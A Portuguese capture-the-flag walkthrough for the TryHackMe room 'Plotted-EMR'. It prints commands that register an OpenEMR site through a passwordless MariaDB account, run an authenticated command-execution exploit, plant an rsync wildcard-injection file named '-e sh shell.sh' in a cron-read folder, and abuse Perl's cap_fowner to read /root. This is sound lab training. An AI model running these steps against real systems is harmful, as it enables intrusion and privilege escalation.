# Plotted-EMR

Sala: [Plotted-EMR](https://tryhackme.com/room/plottedemr) · Categoria: Challenge · Dificuldade: Hard

## Preparação

Inicie somente a **Lab Machine** e use a Kali conectada à VPN. Na instância examinada, `nmap` encontrou FTP (21), SSH (22), HTTP (80), MariaDB (5900) e OpenEMR na porta 8890. Substitua o IP pelo da sua máquina:

```bash
IP='<IP_DA_LAB_MACHINE>'
BASE="http://$IP:8890/portal"
nmap -sV -p21,22,80,5900,8890 "$IP"
mysql -h "$IP" -P 5900 -u admin -e 'SHOW DATABASES;'
curl -fsS "$BASE/admin.php" | head
```

O MariaDB aceita o usuário `admin` **sem senha** nessa versão do laboratório. A página pública de administração do OpenEMR permite cadastrar outro site. Crie um site de teste independente para trabalhar sem modificar o `default`, que já pertence à sala. Escolha senhas próprias para o banco e para o administrador desse site.

No assistente `/portal/setup.php`, avance pelos estados 0, 1 e 2 com o identificador de site escolhido. Nos estados 3 e 4, informe o servidor de banco da Lab Machine, porta 5900, novo banco, usuário e senha do banco, `admin` como administrador MariaDB com senha vazia, e um novo administrador OpenEMR. Conclua os estados 5, 6 e 7. O fluxo abaixo reproduz o cadastro na versão examinada; se a interface mudar, preencha os mesmos campos pelo assistente visível:

```bash
SITE='emr-lab'
DB_NAME='emr_lab'
DB_USER='emr_lab'
DB_PASS='SenhaTemporariaDoBanco'
ADMIN_USER='emradmin'
ADMIN_PASS='SenhaTemporariaDoEMR'

for state in 0 1 2; do
  curl -sS -o /dev/null -X POST "$BASE/setup.php" \
    --data-urlencode "state=$state" --data-urlencode "site=$SITE" \
    --data-urlencode 'inst=1'
done
for state in 3 4; do
  curl -sS -o /dev/null -X POST "$BASE/setup.php" \
    --data-urlencode "state=$state" --data-urlencode "site=$SITE" \
    --data-urlencode 'inst=1' --data-urlencode "server=$IP" \
    --data-urlencode 'port=5900' --data-urlencode "dbname=$DB_NAME" \
    --data-urlencode "login=$DB_USER" --data-urlencode "pass=$DB_PASS" \
    --data-urlencode 'root=admin' --data-urlencode 'rootpass=' \
    --data-urlencode "loginhost=$IP" --data-urlencode 'collate=utf8_general_ci' \
    --data-urlencode 'source_site_id=default' \
    --data-urlencode "iuser=$ADMIN_USER" --data-urlencode "iuserpass=$ADMIN_PASS" \
    --data-urlencode 'iufname=Lab' --data-urlencode 'iuname=Admin' \
    --data-urlencode 'igroup=Default'
done
for state in 5 6 7; do
  curl -sS -o /dev/null -X POST "$BASE/setup.php" \
    --data-urlencode "state=$state" --data-urlencode "site=$SITE"
done
```

Confira o novo banco com `SHOW DATABASES;` e autentique o administrador na página do site criado. O [exploit 45161 do Exploit Database](https://www.exploit-db.com/exploits/45161) explora execução de comandos autenticada no OpenEMR 5.0.1.3. Ele fixa `site=default` na URL de login e altera as configurações globais do site autenticado. Faça uma **cópia** e troque apenas esse parâmetro pelo site de teste:

```bash
searchsploit -m 45161
sed "s/site=default/site=$SITE/" 45161.py > openemr_lab.py
python2 openemr_lab.py "$BASE" -u "$ADMIN_USER" -p "$ADMIN_PASS" \
  -c 'id > /var/www/html/portal/probe_lab.txt'
curl -fsS "$BASE/probe_lab.txt"
```

O retorno `uid=33(www-data)` confirma execução. O texto `Payload executed` do exploit confirma apenas a resposta HTTP; confira sempre o arquivo gerado para validar o comando. Os comandos dos exemplos escrevem resultados num arquivo temporário servido pelo OpenEMR, porque o exploit não imprime a saída do comando.

## Tarefa 1, pergunta 1 - Ready?

Leia a introdução e marque a pergunta para liberar a tarefa de exploração.

Resposta: sem entrada; clique em **Check**.

## Tarefa 2, pergunta 1 - What is flag 1?

Com execução como `www-data`, localize o arquivo deixado em `/var/www` e leia `ThisFileIsInteresting`. Redirecione a saída para o arquivo temporário e consulte-o pelo HTTP:

```bash
python2 openemr_lab.py "$BASE" -u "$ADMIN_USER" -p "$ADMIN_PASS" \
  -c 'find /var/www -maxdepth 2 -type f > /var/www/html/portal/probe_lab.txt'
curl -fsS "$BASE/probe_lab.txt" | grep ThisFileIsInteresting

python2 openemr_lab.py "$BASE" -u "$ADMIN_USER" -p "$ADMIN_PASS" \
  -c 'cat /var/www/ThisFileIsInteresting > /var/www/html/portal/probe_lab.txt'
curl -fsS "$BASE/probe_lab.txt"
```

Resposta: `THM{EMR...}`

## Tarefa 2, pergunta 2 - What is user.txt?

Leia `/etc/crontab` com a mesma técnica. Há uma tarefa executada a cada minuto como `plot_admin` que faz `cd /var/www/html/portal/config && rsync -t * plot_admin@127.0.0.1:~/backup`. O diretório `config` pertence a `www-data` e é gravável por esse usuário. A expansão de `*` aceita um arquivo cujo nome é interpretado pelo `rsync` como a opção `-e sh shell.sh`; assim, o shell script nesse diretório roda com a identidade de `plot_admin`.

Use o [auxiliar de gravação do cron](scripts/plotted_emr_stage.py) para codificar e enviar cada linha separadamente pelo exploit. Ele também cria o arquivo de nome `-e sh shell.sh`:

```bash
cat > user-cron.sh <<'EOF'
cat /home/plot_admin/user.txt > /home/plot_admin/u
EOF
python3 scripts/plotted_emr_stage.py --url "$BASE" --exploit ./openemr_lab.py \
  --user "$ADMIN_USER" --password "$ADMIN_PASS" user-cron.sh
```

Aguarde o próximo minuto do cron e leia a cópia. Nessa instância, o Apache tem `PrivateTmp=yes`: um resultado escrito pelo cron em `/tmp` não aparece na visão de `/tmp` dos comandos PHP. Use `/home/plot_admin`, como acima. A pasta pessoal pode ser atravessada e o arquivo novo fica legível para `www-data`.

```bash
python2 openemr_lab.py "$BASE" -u "$ADMIN_USER" -p "$ADMIN_PASS" \
  -c 'cat /home/plot_admin/u > /var/www/html/portal/probe_lab.txt 2>&1'
curl -fsS "$BASE/probe_lab.txt"
```

Se ainda não houver arquivo, confira o horário da máquina e a linha de cron antes de repetir. O script pode ser confirmado por `cat /var/www/html/portal/config/shell.sh` usando o mesmo redirecionamento para `probe_lab.txt`.

Resposta: `1ae...`

## Tarefa 2, pergunta 3 - What is root.txt?

Enumere as capacidades locais: `/usr/bin/perl` tem `cap_fowner+ep`. O ACL impede `www-data` de executar esse binário diretamente, mas `plot_admin` consegue. Substitua o script lido pelo cron por uma etapa que usa Perl para permitir travessia temporária de `/root` e leitura de `root.txt`, depois copia seu conteúdo para a pasta de `plot_admin`:

```bash
cat > root-cron.sh <<'EOF'
/usr/bin/perl -e 'chmod 0755,q(/root)'
/usr/bin/perl -e 'chmod 0644,q(/root/root.txt)'
cat /root/root.txt > /home/plot_admin/r
EOF
python3 scripts/plotted_emr_stage.py --url "$BASE" --exploit ./openemr_lab.py \
  --user "$ADMIN_USER" --password "$ADMIN_PASS" root-cron.sh
```

Após a próxima execução do cron, leia a cópia e extraia a sequência hexadecimal da flag:

```bash
python2 openemr_lab.py "$BASE" -u "$ADMIN_USER" -p "$ADMIN_PASS" \
  -c 'cat /home/plot_admin/r > /var/www/html/portal/probe_lab.txt 2>&1'
curl -fsS "$BASE/probe_lab.txt" | grep -Eo '[a-f0-9]{32}'
```

Restaure as permissões originais examinadas na instância (`0400` no arquivo e `0700` na pasta) com outra passagem do cron e remova os arquivos temporários antes de encerrar a Lab Machine:

```bash
cat > restore-cron.sh <<'EOF'
/usr/bin/perl -e 'chmod 0400,q(/root/root.txt)'
/usr/bin/perl -e 'chmod 0700,q(/root)'
EOF
python3 scripts/plotted_emr_stage.py --url "$BASE" --exploit ./openemr_lab.py \
  --user "$ADMIN_USER" --password "$ADMIN_PASS" restore-cron.sh
# Aguarde a próxima execução e confirme que /root voltou a 0700.
```

Remova primeiro o arquivo `-e sh shell.sh` para impedir novas execuções; depois apague `shell.sh`, os arquivos temporários de resultado e a cópia local do exploit. A Lab Machine é descartável, mas não deixe as permissões de `/root` alteradas enquanto ela ainda está ativa.

Resposta: `827...`

## Arquivos auxiliares

| Arquivo | Uso |
| --- | --- |
| [plotted_emr_stage.py](scripts/plotted_emr_stage.py) | Grava o script linha a linha pelo exploit 45161 e prepara o argumento `-e` do `rsync` para o próximo cron. |
